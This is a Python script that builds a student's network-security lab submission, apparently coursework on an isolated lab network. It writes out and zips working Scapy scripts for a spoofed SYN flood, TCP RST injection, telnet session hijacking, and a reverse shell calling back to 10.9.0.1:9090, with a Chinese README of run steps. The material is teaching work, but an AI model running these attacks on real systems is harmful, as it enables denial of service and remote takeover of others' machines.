# -*- coding: utf-8 -*-
import os
import zipfile

BASE = r"D:\forcollege\wlgfjs\lab12_work\lab12_code_2023141420127"
os.makedirs(BASE, exist_ok=True)

files = {}

files["synflood.py"] = '''#!/usr/bin/env python3
"""任务 1:SYN 泛洪攻击(Python 版)
向 victim(10.9.0.5)的 telnet 端口发送伪造源 IP/端口/序号的 SYN。
"""

from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip = IP(dst="10.9.0.5")          # victim
tcp = TCP(dport=23, flags='S')   # telnet
pkt = ip / tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))   # 随机源 IP
    pkt[TCP].sport = getrandbits(16)                  # 随机源端口
    pkt[TCP].seq = getrandbits(32)                    # 随机序列号
    send(pkt, verbose=0)
'''

files["rst.py"] = '''#!/usr/bin/env python3
"""任务 2:手工构造 TCP RST 报文
参数取自抓包:客户端端口、客户端下一个序列号(Next sequence number)。
注意:src 必须与发起 telnet 的客户端一致,否则服务器不会接受该 RST。
"""

from scapy.all import IP, TCP, send, ls

SERVER = "10.9.0.5"      # victim
CLIENT = "10.9.0.7"      # telnet 客户端(user2)
SPORT = 45250            # 抓包得到的客户端端口
SEQ = 923696642          # 抓包得到的 next sequence number

ip = IP(src=CLIENT, dst=SERVER)
tcp = TCP(sport=SPORT, dport=23, flags="R", seq=SEQ)
pkt = ip / tcp

ls(pkt)
send(pkt, verbose=0)
'''

files["rst_auto.py"] = '''#!/usr/bin/env python3
"""任务 2(可选):嗅探后立即发送 RST
抓到客户端->服务器的报文后,用 seq + 载荷长度作为新的 seq,立刻发送,
避免手工填写的序号过期。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={pkt[TCP].sport} seq={seq} ack={ack}")

ip = IP(src=CLIENT, dst=SERVER)
tcp = TCP(sport=pkt[TCP].sport, dport=23, flags="R", seq=seq)
send(ip / tcp, verbose=0)
print("RST sent")
'''

files["hijack.py"] = '''#!/usr/bin/env python3
"""任务 3:TCP 会话劫持
嗅探客户端->服务器的报文,立刻注入命令。先用 touch /tmp/hijacked 验证,
后改为 id > /tmp/id.txt 验证命令执行者身份。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]

# 二选一:
# CMD = b"touch /tmp/hijacked\\n"
CMD = b"id > /tmp/id.txt\\n"

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

sport = pkt[TCP].sport
seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={sport} seq={seq} ack={ack} len={len(pkt[TCP].payload)}")

send(IP(src=CLIENT, dst=SERVER) /
     TCP(sport=sport, dport=23, flags="PA", seq=seq, ack=ack) / CMD,
     verbose=0)
print("injected")
'''

files["reverseshell.py"] = '''#!/usr/bin/env python3
"""任务 4:通过会话劫持建立反向 shell
先在 attacker 上 nc -lnv 9090 监听,再运行本脚本并到 telnet 窗口按回车。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]
CMD = b"/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1\\n"

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

sport = pkt[TCP].sport
seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={sport} seq={seq} ack={ack}")

send(IP(src=CLIENT, dst=SERVER) /
     TCP(sport=sport, dport=23, flags="PA", seq=seq, ack=ack) / CMD,
     verbose=0)
print("reverse shell command injected")
'''

files["README.md"] = '''# TCP/IP 攻击实验代码说明

姓名:陈思妍  学号:2023141420127

| 文件 | 对应任务 | 说明 |
| --- | --- | --- |
| synflood.py | 任务 1.1 | 补全后的 Python SYN 泛洪程序(随机源 IP/端口/序号) |
| rst.py | 任务 2.3 | 手工构造的 RST 报文(参数取自抓包) |
| rst_auto.py | 任务 2.4 | 嗅探后立即发送 RST,避免序号过期 |
| hijack.py | 任务 3 | 嗅探后注入命令,验证 /tmp/id.txt |
| reverseshell.py | 任务 4 | 注入反向 shell,回连 10.9.0.1:9090 |

说明:C 版 `synflood.c` 由实验 Labsetup 的 `volumes/` 目录提供,未做修改,故不重复收录。

## 使用方法

所有脚本放在 Labsetup 的 `volumes/` 目录(容器内为 `/volumes`),在 seed-attacker 容器中运行
(host 模式,可嗅探容器间流量);也可在 VM 上用 `sudo python3` 运行。

```bash
# 0) 环境约定
#    attacker = 10.9.0.1
#    victim   = 10.9.0.5(受害 telnet 服务器)
#    user1    = 10.9.0.6,user2 = 10.9.0.7(客户端)
#    容器内 seed 帐户口令 dees

# 1) SYN 泛洪
# victim:
sysctl -w net.ipv4.tcp_syncookies=0
sysctl -w net.ipv4.tcp_max_syn_backlog=80
ip tcp_metrics flush
# attacker(可开多个实例):
python3 /volumes/synflood.py

# 2) RST(先建立 user2 -> victim 的 telnet 会话)
python3 /volumes/rst_auto.py     # 看到 listening 后在 telnet 里按回车

# 3) 会话劫持
python3 /volumes/hijack.py       # 在 victim 上查看 /tmp/id.txt

# 4) 反向 shell
# attacker:
nc -lnv 9090
# 另一个终端:
python3 /volumes/reverseshell.py # 在 telnet 里按回车
```

## 注意事项

1. 每次测试前确认 victim 上只有一条 telnet 会话:
   `ss -H -tn state established '( sport = :23 )'`,多余会话用 Ctrl-] quit 或 kill 掉对应 telnetd PID。
2. 抓包/注入类脚本要在 `listening on ...` 出现后,到 **telnet 窗口**按回车触发;只敲字符不回车时,
   行模式不会发送数据。
3. RST/劫持的 seq 必须是"服务器期望的下一个字节";抓包与发送之间不要隔太久,否则序号会前进。
4. 做完 SYN 泛洪后记得 `pkill -f synflood.py`,否则会干扰后面的抓包和注入。
'''

for name, content in files.items():
    with open(os.path.join(BASE, name), "w", encoding="utf-8", newline="\n") as f:
        f.write(content)

zip_path = r"D:\forcollege\wlgfjs\homework\lab12_code_2023141420127.zip"
if os.path.exists(zip_path):
    os.remove(zip_path)
with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
    for name in files:
        z.write(os.path.join(BASE, name), os.path.join("lab12_code_2023141420127", name))

print("zip:", zip_path, os.path.getsize(zip_path))
for name in files:
    print(" ", name, os.path.getsize(os.path.join(BASE, name)))
